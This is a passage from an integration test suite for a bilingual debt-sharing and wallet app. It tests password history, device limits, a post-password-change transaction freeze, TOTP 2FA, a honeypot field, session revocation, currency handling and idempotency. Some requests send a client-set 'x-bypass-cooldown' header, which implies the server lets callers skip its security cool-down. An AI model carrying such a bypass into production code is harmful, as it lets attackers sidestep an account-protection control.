      const loginFailPass4 = await request(server).post('/api/auth/login').send({ identifier: uHist, password: pass4 });
      expect(loginFailPass4.status).toBe(401);

      // 5b. Login with re-accepted pass1 SUCCEEDS (HTTP 200)
      const loginSuccessPass1Again = await request(server).post('/api/auth/login').send({ identifier: uHist, password: pass1 });
      expect(loginSuccessPass1Again.status).toBe(200);

      // -------------------------------------------------------------------------
      // PART B: Password History & 4-Cycle Rotation via Forgot Password / Email OTP (/api/auth/reset-password-with-otp)
      // -------------------------------------------------------------------------
      const uResetUser = `reset_hist_${Date.now()}`;
      const eResetUser = `${uResetUser}@gmail.com`;
      const rPass1 = 'ResetPassInit#2026!';
      const rPass2 = 'ResetPassTwo#2026!';
      const rPass3 = 'ResetPassThree#2026!';
      const rPass4 = 'ResetPassFour#2026!';

      // 1. Register new user with rPass1 & verify initial login
      const regReset = await request(server)
        .post('/api/auth/register-init')
        .send({ username: uResetUser, email: eResetUser, password: rPass1, name: 'Reset History User' });
      expect([200, 201]).toContain(regReset.status);
      const resetUserId = regReset.body.user.id;

      // Verify email so account is verified and eligible for password reset via email
      const vOtpRes = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({ email: eResetUser, userId: resetUserId });
      const vCode = await fetchTestOtp(eResetUser, vOtpRes.body?.code);
      const vConf = await request(server)
        .post('/api/auth/confirm-verify-email-otp')
        .send({ email: eResetUser, userId: resetUserId, otp: vCode });
      expect(vConf.status).toBe(200);

      const initResetLogin = await request(server).post('/api/auth/login').send({ identifier: eResetUser, password: rPass1 });
      expect(initResetLogin.status).toBe(200);

      const getOtpForReset = async () => {
        await request(server).post('/api/test/reset');
        const s = await request(server).post('/api/auth/send-reset-otp').send({ email: eResetUser, userId: resetUserId });
        expect(s.status).toBe(200);
        const code = await fetchTestOtp(eResetUser, s.body?.code);
        expect(code).toBeTruthy();
        return code;
      };

      // 2. Cycle 1: Reset via OTP to rPass2
      const otp1 = await getOtpForReset();
      const doReset1 = await request(server).post('/api/auth/reset-password-with-otp').send({
        email: eResetUser,
        userId: resetUserId,
        otp: otp1,
        newPassword: rPass2,
        confirmPassword: rPass2,
      });
      expect(doReset1.status).toBe(200);

      // 2a. Login with old rPass1 FAILS (HTTP 401)
      const rLoginFail1 = await request(server).post('/api/auth/login').send({ identifier: eResetUser, password: rPass1 });
      expect(rLoginFail1.status).toBe(401);

      // 2b. Login with new rPass2 SUCCEEDS (HTTP 200)
      const rLoginSuccess2 = await request(server).post('/api/auth/login').send({ identifier: eResetUser, password: rPass2 });
      expect(rLoginSuccess2.status).toBe(200);

      // 2c. Attempt to reset back to rPass1 via OTP (in last 3) -> MUST FAIL (HTTP 400)
      const otpReuse1 = await getOtpForReset();
      const doReuse1 = await request(server).post('/api/auth/reset-password-with-otp').send({
        email: eResetUser,
        userId: resetUserId,
        otp: otpReuse1,
        newPassword: rPass1,
        confirmPassword: rPass1,
      });
      expect(doReuse1.status).toBe(400);
      expect(doReuse1.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

      // 3. Cycle 2: Reset via OTP to rPass3
      const otp2 = await getOtpForReset();
      const doReset2 = await request(server).post('/api/auth/reset-password-with-otp').send({
        email: eResetUser,
        userId: resetUserId,
        otp: otp2,
        newPassword: rPass3,
        confirmPassword: rPass3,
      });
      expect(doReset2.status).toBe(200);

      // 3a. Login with old rPass2 FAILS (HTTP 401)
      const rLoginFail2 = await request(server).post('/api/auth/login').send({ identifier: eResetUser, password: rPass2 });
      expect(rLoginFail2.status).toBe(401);

      // 3b. Login with new rPass3 SUCCEEDS (HTTP 200)
      const rLoginSuccess3 = await request(server).post('/api/auth/login').send({ identifier: eResetUser, password: rPass3 });
      expect(rLoginSuccess3.status).toBe(200);

      // 3c. Attempt to reset to rPass2 via OTP -> MUST FAIL (HTTP 400)
      const otpReuse2 = await getOtpForReset();
      const doReuse2 = await request(server).post('/api/auth/reset-password-with-otp').send({
        email: eResetUser,
        userId: resetUserId,
        otp: otpReuse2,
        newPassword: rPass2,
        confirmPassword: rPass2,
      });
      expect(doReuse2.status).toBe(400);
      expect(doReuse2.body.error).toMatch(/كلمة مرور تم استخدامها مسبقاً/i);

      // 4. Cycle 3: Reset via OTP to rPass4 (now history is [rPass2, rPass3, rPass4]; rPass1 is pushed out)
      const otp3 = await getOtpForReset();
      const doReset3 = await request(server).post('/api/auth/reset-password-with-otp').send({
        email: eResetUser,
        userId: resetUserId,
        otp: otp3,
        newPassword: rPass4,
        confirmPassword: rPass4,
      });
      expect(doReset3.status).toBe(200);

      // 4a. Login with old rPass3 FAILS (HTTP 401)
      const rLoginFail3 = await request(server).post('/api/auth/login').send({ identifier: eResetUser, password: rPass3 });
      expect(rLoginFail3.status).toBe(401);

      // 4b. Login with new rPass4 SUCCEEDS (HTTP 200)
      const rLoginSuccess4 = await request(server).post('/api/auth/login').send({ identifier: eResetUser, password: rPass4 });
      expect(rLoginSuccess4.status).toBe(200);

      // 5. Cycle 4: rPass1 is now outside the last 3 passwords -> Resetting back to rPass1 via OTP MUST SUCCEED (HTTP 200)!
      const otpCycle4 = await getOtpForReset();
      const doResetBackTo1 = await request(server)
        .post('/api/auth/reset-password-with-otp')
        .set('x-bypass-cooldown', 'true')
        .send({
          email: eResetUser,
          userId: resetUserId,
          otp: otpCycle4,
          newPassword: rPass1,
          confirmPassword: rPass1,
        });
      expect(doResetBackTo1.status).toBe(200);
      expect(doResetBackTo1.body.success).toBe(true);

      // 5a. Login with superseded rPass4 FAILS (HTTP 401)
      const rLoginFail4 = await request(server).post('/api/auth/login').send({ identifier: eResetUser, password: rPass4 });
      expect(rLoginFail4.status).toBe(401);

      // 5b. Login with resurrected rPass1 SUCCEEDS (HTTP 200)
      const rLoginSuccess1Again = await request(server).post('/api/auth/login').send({ identifier: eResetUser, password: rPass1 });
      expect(rLoginSuccess1Again.status).toBe(200);
    });

    // 4. Device Fingerprinting (Max 5 sub-accounts / 24h)
    it('enforces device fingerprinting limit: max 5 sub-accounts per device within 24 hours', async () => {
      const devIp = '198.51.100.99';
      const devId = `dev_fingerprint_${Date.now()}`;
      const ownerId = `usr_owner_${Date.now()}`;

      // Create 5 sub-accounts consecutively from the same device
      for (let i = 1; i <= 5; i++) {
        const subRes = await request(server)
          .post('/api/sync/accounts')
          .set('X-Forwarded-For', devIp)
          .set('x-device-id', devId)
          .send({
            userId: ownerId,
            accounts: [
              {
                id: `acc_sub_${i}_${Date.now()}`,
                name: `Sub Account ${i}`,
                username: `sub_${i}_${Date.now()}`,
                email: `sub_${i}_${Date.now()}@gmail.com`,
              },
            ],
          });
        expect([200, 201]).toContain(subRes.status);
      }

      // 6th sub-account creation from the same device within 24h MUST be rejected with HTTP 429
      const sixthId = `acc_sub_6_${Date.now()}`;
      const overLimitRes = await request(server)
        .post('/api/sync/accounts')
        .set('X-Forwarded-For', devIp)
        .set('x-device-id', devId)
        .send({
          userId: ownerId,
          accounts: [
            {
              id: sixthId,
              name: 'Sub Account 6',
              username: `sub_6_${Date.now()}`,
              email: `sub_6_${Date.now()}@gmail.com`,
            },
          ],
        });
      expect(overLimitRes.status).toBe(429);
      expect(overLimitRes.body.success).toBe(false);
      expect(overLimitRes.body.error).toBe('تم بلوغ الحد الأقصى المسموح به، يرجى المحاولة بعد ٢٤ ساعة.');

      // Verify 6th account was NOT persisted
      const storedAfterLimit = await request(server).post('/api/sync/get-accounts').send({ userId: ownerId });
      expect((storedAfterLimit.body.accounts || []).some((a: any) => a.id === sixthId)).toBe(false);
    });

    // 5. Financial Cool-Down Period (24 hours / 1 full day freeze on sensitive financial transactions)
    it('applies a 24-hour (1 full day) cool-down freezing sensitive online financial transactions after password change', async () => {
      const tsCool = Date.now();
      const uCool = `cool_${tsCool}`;
      const eCool = `${uCool}@gmail.com`;
      const uPartner = `coolpartner_${tsCool}`;
      const ePartner = `${uPartner}@gmail.com`;
      const reg = await request(server)
        .post('/api/auth/register-init')
        .send({ username: uCool, email: eCool, password: 'F@irSh@re#2026!Str0ng', name: 'Cool Down User' });
      const coolUserId = reg.body.user.id;
      const regPartner = await request(server)
        .post('/api/auth/register-init')
        .send({ username: uPartner, email: ePartner, password: 'F@irSh@re#2026!Str0ng', name: 'Cool Partner' });
      const partnerId = regPartner.body.user.id;

      // Verify emails cleanly before establishing mutual friendship
      for (const [uid, em] of [[coolUserId, eCool], [partnerId, ePartner]]) {
        const otpRes = await request(server).post('/api/auth/send-verification-otp').send({ email: em, userId: uid });
        const otpCode = await fetchTestOtp(em, otpRes.body?.code);
        await request(server).post('/api/auth/confirm-verify-email-otp').send({ userId: uid, email: em, otp: otpCode });
      }

      // Establish mutual friendship & fund wallet before password change
      const fr1 = await request(server).post('/api/friends/send-request').send({ senderUserId: coolUserId, senderUsername: uCool, targetUsername: uPartner });
      expect(fr1.status).toBe(200);
      if (fr1.body?.request?.id) {
        const acc = await request(server).post('/api/friends/respond').send({ requestId: fr1.body.request.id, username: uPartner, action: 'ACCEPT' });
        expect(acc.status).toBe(200);
      }
      await request(server).post('/api/sync/backup').send({
        userId: coolUserId, accountId: coolUserId, mode: 'ONLINE', walletCash: 2000, walletCurrency: 'USD', contacts: [], transactions: [],
      });

      // Baseline transaction BEFORE password change succeeds (HTTP 200)
      const beforeTx = await request(server)
        .post('/api/transactions/create-online')
        .send({
          senderUserId: coolUserId,
          senderUsername: uCool,
          targetUsername: uPartner,
          transaction: {
            id: `tx_before_cool_${tsCool}`,
            originalAmount: 100,
            signedAmount: -100,
            originalCurrency: 'USD',
            flowType: 'YOU_PAID_THEM',
            mode: 'ONLINE',
            status: 'PENDING_APPROVAL',
          },
        });
      expect(beforeTx.status).toBe(200);

      // Change password -> activates 24h cool-down
      const chPass = await request(server)
        .post('/api/auth/change-password')
        .send({
          userId: coolUserId,
          oldPassword: 'F@irSh@re#2026!Str0ng',
          newPassword: 'BrandNew#Pass!456',
          confirmPassword: 'BrandNew#Pass!456',
        });
      expect(chPass.status).toBe(200);

      // Attempt sensitive financial transaction with valid friend during cool-down period -> MUST freeze (403)
      const txAttempt = await request(server)
        .post('/api/transactions/create-online')
        .send({
          senderUserId: coolUserId,
          senderUsername: uCool,
          targetUsername: uPartner,
          transaction: {
            id: `tx_during_cool_${tsCool}`,
            originalAmount: 500,
            signedAmount: -500,
            originalCurrency: 'USD',
            flowType: 'YOU_PAID_THEM',
            mode: 'ONLINE',
            status: 'PENDING_APPROVAL',
          },
        });
      expect(txAttempt.status).toBe(403);
      expect(txAttempt.body.inCoolDown).toBe(true);
      expect(txAttempt.body.remainingMinutes).toBeGreaterThan(0);
      expect(txAttempt.body.freezeDurationHours).toBe(24);
      expect(txAttempt.body.error).toMatch(/مجمدة مؤقتاً|temporarily frozen/i);
    });

    // 6. Two-Factor Authentication (2FA / TOTP) Setup, Unique Secret & Verification
    it('generates unique TOTP secrets, configures 2FA, and validates TOTP codes', async () => {
      const u2fa1 = `totp1_${Date.now()}`;
      const u2fa2 = `totp2_${Date.now()}`;

      const reg1 = await request(server).post('/api/auth/register-init').send({
        username: u2fa1, email: `${u2fa1}@gmail.com`, password: 'F@irSh@re#2026!Str0ng', name: '2FA User 1'
      });
      const reg2 = await request(server).post('/api/auth/register-init').send({
        username: u2fa2, email: `${u2fa2}@gmail.com`, password: 'F@irSh@re#2026!Str0ng', name: '2FA User 2'
      });

      const setup1 = await request(server).post('/api/auth/2fa/setup').send({ userId: reg1.body.user.id });
      const setup2 = await request(server).post('/api/auth/2fa/setup').send({ userId: reg2.body.user.id });

      expect(setup1.status).toBe(200);
      expect(setup2.status).toBe(200);
      expect(setup1.body.secret).toBeTruthy();
      expect(setup2.body.secret).toBeTruthy();
      // Guarantees TOTP secret uniqueness across accounts
      expect(setup1.body.secret).not.toBe(setup2.body.secret);
      expect(setup1.body.otpauthUrl).toContain('otpauth://totp/');

      // Rejects invalid TOTP code on enable
      const badEnable = await request(server).post('/api/auth/2fa/enable').send({
        userId: reg1.body.user.id,
        secret: setup1.body.secret,
        totpCode: '000000',
      });
      expect(badEnable.status).toBe(400);
      expect(badEnable.body.success).toBe(false);

      // Enables 2FA with valid RFC 6238 TOTP code and enforces 2FA on login
      const validCode1 = computeTestTotpCode(setup1.body.secret);
      const okEnable = await request(server).post('/api/auth/2fa/enable').send({
        userId: reg1.body.user.id,
        secret: setup1.body.secret,
        totpCode: validCode1,
      });
      expect(okEnable.status).toBe(200);
      expect(okEnable.body.twoFactorEnabled).toBe(true);

      const loginNeeds2fa = await request(server).post('/api/auth/login').send({
        identifier: u2fa1,
        password: 'F@irSh@re#2026!Str0ng',
      });
      expect(loginNeeds2fa.body.requires2FA).toBe(true);

      const loginWithTotp = await request(server).post('/api/auth/login').send({
        identifier: u2fa1,
        password: 'F@irSh@re#2026!Str0ng',
        totpCode: computeTestTotpCode(setup1.body.secret, 1),
      });
      expect(loginWithTotp.status).toBe(200);
      expect(loginWithTotp.body.success).toBe(true);
    });

    // 7. Universal Honeypot on ALL 5 Core Scopes (HTTP 403 & isBot: true)
    it('strictly enforces Honeypot trap returning HTTP 403 and isBot: true across all 5 scopes', async () => {
      const uHp = `hp_${Date.now()}`;
      // Scope 1: Registration
      const r1 = await request(server)
        .post('/api/auth/register-init')
        .send({ username: uHp, email: `${uHp}@gmail.com`, password: 'F@irSh@re#2026!Str0ng', name: 'HP', fax_number: '123' });
      expect(r1.status).toBe(403);
      expect(r1.body.isBot).toBe(true);

      // Scope 2: Accounts List
      const r2a = await request(server)
        .post('/api/sync/accounts')
        .send({ userId: 'u1', accounts: [], fax_number: '123' });
      expect(r2a.status).toBe(403);
      expect(r2a.body.isBot).toBe(true);

      const r2b = await request(server)
        .post('/api/sync/backup')
        .send({ userId: 'u1', accountId: 'accounts_list', transactions: [], fax_number: '123' });
      expect(r2b.status).toBe(403);
      expect(r2b.body.isBot).toBe(true);

      // Scope 3: Login
      const r3 = await request(server)
        .post('/api/auth/login')
        .send({ identifier: uHp, password: 'AnyPassword123!', fax_number: '123' });
      expect(r3.status).toBe(403);
      expect(r3.body.isBot).toBe(true);

      // Scope 4: Change Password
      const r4a = await request(server)
        .post('/api/auth/change-password')
        .send({ oldPassword: 'old', newPassword: 'new', confirmPassword: 'new', fax_number: '123' });
      expect(r4a.status).toBe(403);
      expect(r4a.body.isBot).toBe(true);

      const r4b = await request(server)
        .post('/api/auth/reset-password-with-otp')
        .send({ email: 'any@gmail.com', otp: '123456', newPassword: 'new', confirmPassword: 'new', fax_number: '123' });
      expect(r4b.status).toBe(403);
      expect(r4b.body.isBot).toBe(true);

      // Scope 5: Change Gmail
      const r5a = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({ userId: 'u1', newEmail: 'new@gmail.com', fax_number: '123' });
      expect(r5a.status).toBe(403);
      expect(r5a.body.isBot).toBe(true);

      const r5b = await request(server)
        .post('/api/auth/verify-email-change')
        .send({ userId: 'u1', otp: '123456', fax_number: '123' });
      expect(r5b.status).toBe(403);
      expect(r5b.body.isBot).toBe(true);
    });

    // 8. Backdating (8 Days) & Session Purge Verification
    it('automatically purges 8-day expired unverified accounts and revokes active sessions with HTTP 401', async () => {
      const uBd = `bd_${Date.now()}`;
      const regBd = await request(server)
        .post('/api/auth/register-init')
        .send({ username: uBd, email: `${uBd}@test.org`, password: 'F@irSh@re#2026!Str0ng', name: 'Backdate' });
      expect([200, 201]).toContain(regBd.status);
      const bdUserId = regBd.body.user.id;
      const bdToken = regBd.body.token;
      expect(bdToken).toBeTruthy();

      // Backdate user by 8 days
      const bdRes = await request(server)
        .post('/api/test/backdate-user')
        .send({ userId: bdUserId, email: `${uBd}@test.org`, daysAgo: 8 });
      expect(bdRes.status).toBe(200);

      // Trigger unverified accounts purge
      const pRes = await request(server).post('/api/test/purge-unverified');
      expect(pRes.status).toBe(200);

      // Validate session -> MUST return 401 with sessionRevoked: true and accountDeleted: true
      const valRes = await request(server)
        .post('/api/auth/validate-session')
        .send({ token: bdToken });
      expect(valRes.status).toBe(401);
      expect(valRes.body.sessionRevoked).toBe(true);
      // Also test sub-account in accounts list backdated by 8 days
      const subId = `sub_bd_${Date.now()}`;
      const subEmail = `${subId}@test.org`;
      const syncSub = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: 'usr_bd_owner',
          accounts: [{ id: subId, name: 'Sub Backdate', username: subId, email: subEmail, emailVerified: false, createdAt: new Date(Date.now() - 8 * 24 * 60 * 60 * 1000).toISOString() }]
        });
      expect([200, 201]).toContain(syncSub.status);
      await request(server).post('/api/test/purge-unverified');
      const checkSub = await request(server).post('/api/auth/check-availability').send({ email: subEmail, username: subId });
      expect(checkSub.body.emailTaken).toBe(false);
      expect(checkSub.body.usernameTaken).toBe(false);
    });

    // 9. Session Revocation on Other Devices Upon Password Change
    it('revokes active sessions on all other devices immediately when password is changed on current device', async () => {
      const uDev = `dev_${Date.now()}`;
      const reg = await request(server)
        .post('/api/auth/register-init')
        .set('x-device-id', 'device_mobile')
        .send({ username: uDev, email: `${uDev}@gmail.com`, password: 'Initial#Pass123!', name: 'Multi Dev' });
      const devUserId = reg.body.user.id;
      const mobileToken = reg.body.token;

      // Change password on desktop device
      const chg = await request(server)
        .post('/api/auth/change-password')
        .set('x-device-id', 'device_desktop')
        .send({
          userId: devUserId,
          oldPassword: 'Initial#Pass123!',
          newPassword: 'BrandNew#Pass456!',
          confirmPassword: 'BrandNew#Pass456!',
          username: uDev,
        });
      expect(chg.status).toBe(200);
      const desktopToken = chg.body.token;
      expect(desktopToken).toBeTruthy();

      // Mobile session (other device with older token) MUST be revoked
      const valMobile = await request(server)
        .post('/api/auth/validate-session')
        .set('x-device-id', 'device_mobile')
        .send({ token: mobileToken });
      expect(valMobile.status).toBe(401);
      expect(valMobile.body.sessionRevoked).toBe(true);

      // Desktop session (current device with fresh token) MUST remain valid
      const valDesktop = await request(server)
        .post('/api/auth/validate-session')
        .set('x-device-id', 'device_desktop')
        .send({ token: desktopToken });
      expect(valDesktop.status).toBe(200);
      expect(valDesktop.body.valid).toBe(true);
    });
  });

  // =========================================================================
  // 16. Comprehensive Financial Integrity, Multi-Currency (All 11 Currencies), Concurrency & Edge Cases
  // =========================================================================
  describe('16. Comprehensive Financial Integrity, Multi-Currency (All 11 Currencies), Concurrency & Edge Cases', () => {
    beforeEach(async () => {
      await ensureFriends(testUserA, testUserB);
    });
    const allCurrencies: CurrencyCode[] = [
      'USD', 'SAR', 'AED', 'LBP', 'EUR', 'GBP', 'EGP', 'TRY', 'INR', 'CAD', 'AUD'
    ];

    // 1. All 11 Currencies Mathematical Rates, Formatting, and Round-Trip Conversion
    it('verifies valid rates, bilingual formatting, and bidirectional conversion for ALL 11 currencies', () => {
      expect(allCurrencies).toHaveLength(11);

      for (const curr of allCurrencies) {
        const meta = CURRENCY_CONFIG[curr];
        expect(meta).toBeDefined();
        expect(meta.rateFromUSD).toBeGreaterThan(0);
        expect(meta.symbolAr).toBeTruthy();
        expect(meta.symbolEn).toBeTruthy();

        // Formatting in Arabic and English
        const formattedAr = formatCurrencyValue(100, curr, true);
        const formattedEn = formatCurrencyValue(100, curr, false);
        expect(formattedAr).toContain(meta.symbolAr);
        expect(formattedEn).toContain(meta.symbolEn);

        // Bidirectional conversion consistency
        const convertedToTarget = convertFromBase(100, curr);
        const backToUSD = convertToBase(convertedToTarget, curr);
        // Mathematical consistency within 1% rounding threshold
        expect(Math.abs(backToUSD - 100)).toBeLessThanOrEqual(1.0);

        // Cross-currency conversion between curr and EUR
        const testInputAmount = curr === 'LBP' ? 895000 : 100;
        const crossConv = convertBetweenCurrencies(testInputAmount, curr, 'EUR');
        expect(crossConv).toBeGreaterThan(0);
      }
    });

    // 2. Real Server Transactions with ALL 11 Currencies
    it('successfully registers online transactions on the server in ALL 11 currencies literally', async () => {
      const currTs = Date.now();
      const currSender = {
        username: `currs_${String(currTs).slice(-6)}`,
        email: `currs_${currTs}@example.com`,
        password: 'Password123!',
        name: 'Curr Sender',
        id: '' as string | undefined,
      };
      const regSenderC = await request(server).post('/api/auth/register-init').send(currSender);
      expect([200, 201]).toContain(regSenderC.status);
      currSender.id = regSenderC.body?.user?.id;
      await verifyTestUserOtp(currSender.email, currSender.id);

      const peerB1 = {
        username: `currb1_${String(currTs).slice(-6)}`,
        email: `currb1_${currTs}@example.com`,
        password: 'Password123!',
        name: 'Curr Peer B1',
        id: '' as string | undefined,
      };
      const regB1 = await request(server).post('/api/auth/register-init').send(peerB1);
      expect([200, 201]).toContain(regB1.status);
      peerB1.id = regB1.body?.user?.id;
      await verifyTestUserOtp(peerB1.email, peerB1.id);
      await ensureFriends({ id: currSender.id, username: currSender.username }, { id: peerB1.id, username: peerB1.username });

      const peerB2 = {
        username: `currb2_${String(currTs).slice(-6)}`,
        email: `currb2_${currTs}@example.com`,
        password: 'Password123!',
        name: 'Curr Peer B2',
        id: '' as string | undefined,
      };
      const regB2 = await request(server).post('/api/auth/register-init').send(peerB2);
      expect([200, 201]).toContain(regB2.status);
      peerB2.id = regB2.body?.user?.id;
      await verifyTestUserOtp(peerB2.email, peerB2.id);
      await ensureFriends({ id: currSender.id, username: currSender.username }, { id: peerB2.id, username: peerB2.username });
      await request(server).post('/api/test/seed-wallet-cash').send({
        userId: currSender.id,
        mode: 'ONLINE',
        walletCash: 5000,
        currency: 'USD',
      });

      for (let ci = 0; ci < allCurrencies.length; ci++) {
        const curr = allCurrencies[ci];
        const targetPeer = ci < 6 ? peerB1 : peerB2;
        const testAmount = curr === 'LBP' ? 895000 : 50;
        const currTxId = `tx_curr_${curr}_${Date.now()}_${Math.random().toString(36).substring(2, 6)}`;
        const txRes = await request(server)
          .post('/api/transactions/create-online')
          .set('x-forwarded-for', `198.51.100.${50 + ci}`)
          .send({
            senderUserId: currSender.id,
            senderUsername: currSender.username,
            senderName: currSender.name,
            targetUsername: targetPeer.username,
            transaction: {
              id: currTxId,
              originalAmount: testAmount,
              signedAmount: curr === 'USD' ? testAmount : convertToBase(testAmount, curr),
              originalCurrency: curr,
              category: 'General',
              type: 'GIVE',
              note: `Test transaction for currency ${curr}`,
            },
          });

        expect(txRes.status).toBe(200);
        expect(txRes.body.success).toBe(true);
        expect(txRes.body.transaction.originalCurrency).toBe(curr);
        expect(txRes.body.transaction.originalAmount).toBe(testAmount);

        await request(server)
          .post('/api/transactions/respond-online')
          .set('x-forwarded-for', `198.51.100.${50 + ci}`)
          .send({
            responderUsername: targetPeer.username,
            senderUsername: currSender.username,
            actionType: 'CONFIRM',
            transactionId: currTxId,
          });
      }
    });

    // 3. Floating-Point Precision Accumulation & Perfect Zero Settlement (0.1 + 0.2 problem)
    it('prevents JavaScript floating-point drift and achieves exact 0.00 SETTLED status after micro-transactions', () => {
      const dummyTxs: Transaction[] = [];
      const contactId = 'cnt_precision_test';
      const contactName = 'Precision Contact';

      // Add 10 micro-transactions of 0.10 USD each (= 1.00 USD total)
      for (let i = 0; i < 10; i++) {
        dummyTxs.push({
          id: `tx_micro_${i}`,
          contactId,
          contactName,
          signedAmount: 0.1,
          originalAmount: 0.1,
          originalCurrency: 'USD',
          category: 'General',
          date: new Date().toISOString(),
        });
      }

      const balanceBeforeSettle = calculateNetBalance(contactId, contactName, dummyTxs, 'USD', false);
      expect(balanceBeforeSettle.netAmount).toBe(1);
      expect(balanceBeforeSettle.status).toBe('YOU_OWE');

      // Add matching settlement transaction (-1.00 USD)
      dummyTxs.push({
        id: 'tx_settle_exact',
        contactId,
        contactName,
        signedAmount: -1.0,
        originalAmount: 1.0,
        originalCurrency: 'USD',
        category: 'General',
        date: new Date().toISOString(),
        settled: true,
      });

      const balanceAfterSettle = calculateNetBalance(contactId, contactName, dummyTxs, 'USD', false);
      expect(balanceAfterSettle.netAmount).toBe(0);
      expect(balanceAfterSettle.status).toBe('SETTLED');
    });

    // 4. Arabic-Indic Numerals & Decimal Comma Parsing (smartParser)
    it('accurately parses Arabic-Indic numerals, Arabic commas, and decimal commas without magnitude errors', () => {
      // Arabic-Indic digits
      const resArabicDigits = parseSignedAmount('+٥٠');
      expect(resArabicDigits.isValid).toBe(true);
      expect(resArabicDigits.amount).toBe(50);

      const resArabicFraction = parseSignedAmount('-١٢.٥');
      expect(resArabicFraction.isValid).toBe(true);
      expect(resArabicFraction.amount).toBe(-12.5);

      // Arabic decimal comma
      const resArabicComma = parseSignedAmount('+٥٠،٧٥');
      expect(resArabicComma.isValid).toBe(true);
      expect(resArabicComma.amount).toBe(50.75);

      // European decimal comma (50,5 should be 50.5, NOT 505!)
      const resDecimalComma = parseSignedAmount('+50,5');
      expect(resDecimalComma.isValid).toBe(true);
      expect(resDecimalComma.amount).toBe(50.5);

      // Thousands comma (1,000 should be 1000)
      const resThousandsComma = parseSignedAmount('+1,000');
      expect(resThousandsComma.isValid).toBe(true);
      expect(resThousandsComma.amount).toBe(1000);
    });

    // 5. Anti-RTL Directional Spoofing Protection
    it('strips RTL override characters and prevents sign inversion or financial text deception', () => {
      // RTL override characters '\u202E' (Right-to-Left Override) attempting to disguise a negative number as positive or vice versa
      const resRtl = parseSignedAmount('\u202E+100\u202C');
      expect(resRtl.isValid).toBe(true);
      expect(resRtl.amount).toBe(100);

      const resRtlNegative = parseSignedAmount('\u202E-75.50\u202C');
      expect(resRtlNegative.isValid).toBe(true);
      expect(resRtlNegative.amount).toBe(-75.5);
    });

    // 6. Double-Tap / Double-Submit Idempotency (Concurrency Protection)
    it('enforces idempotency on repeated transaction submission and prevents double-debt creation', async () => {
      const idemTs = Date.now();
      const idemTarget = {
        username: `idempb_${String(idemTs).slice(-6)}`,
        email: `idempb_${idemTs}@example.com`,
        password: 'Password123!',
        name: 'Idem Target',
        id: '' as string | undefined,
      };
      const regIdem = await request(server).post('/api/auth/register-init').send(idemTarget);
      expect([200, 201]).toContain(regIdem.status);
      idemTarget.id = regIdem.body?.user?.id;
      await verifyTestUserOtp(idemTarget.email, idemTarget.id);
      await ensureFriends(testUserA, { id: idemTarget.id, username: idemTarget.username });
      await request(server).post('/api/test/seed-wallet-cash').send({
        userId: testUserA.id,
        mode: 'ONLINE',
        walletCash: 5000,
        currency: 'USD',
      });

      const sharedTxId = `tx_double_tap_${Date.now()}`;
      const idemKey = `idem_key_seq_${Date.now()}`;
      const txPayload = {
        idempotencyKey: idemKey,
        senderUserId: testUserA.id,
        senderUsername: testUserA.username,
        senderName: testUserA.name,
        targetUsername: idemTarget.username,
        transaction: {
          id: sharedTxId,
          idempotencyKey: idemKey,
          originalAmount: 150,
          signedAmount: -150,
          flowType: 'YOU_PAID_THEM',
          originalCurrency: 'USD',
          category: 'Shopping',
          note: 'Idempotency Double Tap Test',
        },
      };

      // A. Sequential idempotent replay MUST hit idempotencyCache (isIdempotentReplay: true)
      const seq1 = await request(server)
        .post('/api/transactions/create-online')
        .set('x-forwarded-for', '198.51.100.71')
        .set('x-idempotency-key', idemKey)
        .send(txPayload);
      expect(seq1.status).toBe(200);
      expect(seq1.body.success).toBe(true);
      expect(seq1.body.isIdempotentReplay).toBeFalsy();

      const seq2 = await request(server)
        .post('/api/transactions/create-online')
        .set('x-forwarded-for', '198.51.100.71')
        .set('x-idempotency-key', idemKey)
        .send(txPayload);
      expect(seq2.status).toBe(200);
      expect(seq2.body.success).toBe(true);
      expect(seq2.body.isIdempotentReplay).toBe(true);

      // B. Concurrent rapid double-tap on a second transaction MUST also create strictly 1 entry in both ledgers
      const concurrentTxId = `tx_double_tap_conc_${Date.now()}`;
      const concurrentIdemKey = `idem_key_conc_${Date.now()}`;
      const concurrentPayload = {
        idempotencyKey: concurrentIdemKey,
        senderUserId: testUserA.id,
        senderUsername: testUserA.username,
        senderName: testUserA.name,
        targetUsername: idemTarget.username,
        transaction: {
          id: concurrentTxId,
          idempotencyKey: concurrentIdemKey,
          originalAmount: 95,
          signedAmount: -95,
          flowType: 'YOU_PAID_THEM',
          originalCurrency: 'USD',
          category: 'Shopping',
          note: 'Idempotency Concurrent Double Tap Test',
        },
      };
      const [res1, res2] = await Promise.all([
        request(server)
          .post('/api/transactions/create-online')
          .set('x-forwarded-for', '198.51.100.72')
          .set('x-idempotency-key', concurrentIdemKey)
          .set('x-bypass-cooldown', 'true')
          .send(concurrentPayload),
        request(server)
          .post('/api/transactions/create-online')
          .set('x-forwarded-for', '198.51.100.72')
          .set('x-idempotency-key', concurrentIdemKey)
          .set('x-bypass-cooldown', 'true')
          .send(concurrentPayload),
      ]);
      expect(res1.status).toBe(200);
      expect(res1.body.success).toBe(true);
      expect(res2.status).toBe(200);
      expect(res2.body.success).toBe(true);

      // Unconditionally verify BOTH target and sender ledgers contain STRICTLY ONE transaction for each ID
      const targetLedgerRes = await request(server)
        .get(`/api/sync/pull?userId=${idemTarget.id}&mode=ONLINE`);
      expect(targetLedgerRes.status).toBe(200);
      expect(Array.isArray(targetLedgerRes.body.transactions)).toBe(true);
      const targetSeqMatches = targetLedgerRes.body.transactions.filter(
        (t: any) => t.id === sharedTxId || t.originalTxId === sharedTxId
      );
      expect(targetSeqMatches.length).toBe(1);
      const targetConcMatches = targetLedgerRes.body.transactions.filter(
        (t: any) => t.id === concurrentTxId || t.originalTxId === concurrentTxId
      );
      expect(targetConcMatches.length).toBe(1);

      const senderLedgerRes = await request(server)
        .get(`/api/sync/pull?userId=${testUserA.id}&mode=ONLINE`);
      expect(senderLedgerRes.status).toBe(200);
      expect(Array.isArray(senderLedgerRes.body.transactions)).toBe(true);
      expect(
        senderLedgerRes.body.transactions.filter((t: any) => t.id === sharedTxId || t.originalTxId === sharedTxId).length
      ).toBe(1);
      expect(
        senderLedgerRes.body.transactions.filter((t: any) => t.id === concurrentTxId || t.originalTxId === concurrentTxId).length
      ).toBe(1);
    });

    // 7. WhatsApp Summary Generation & URL Safety
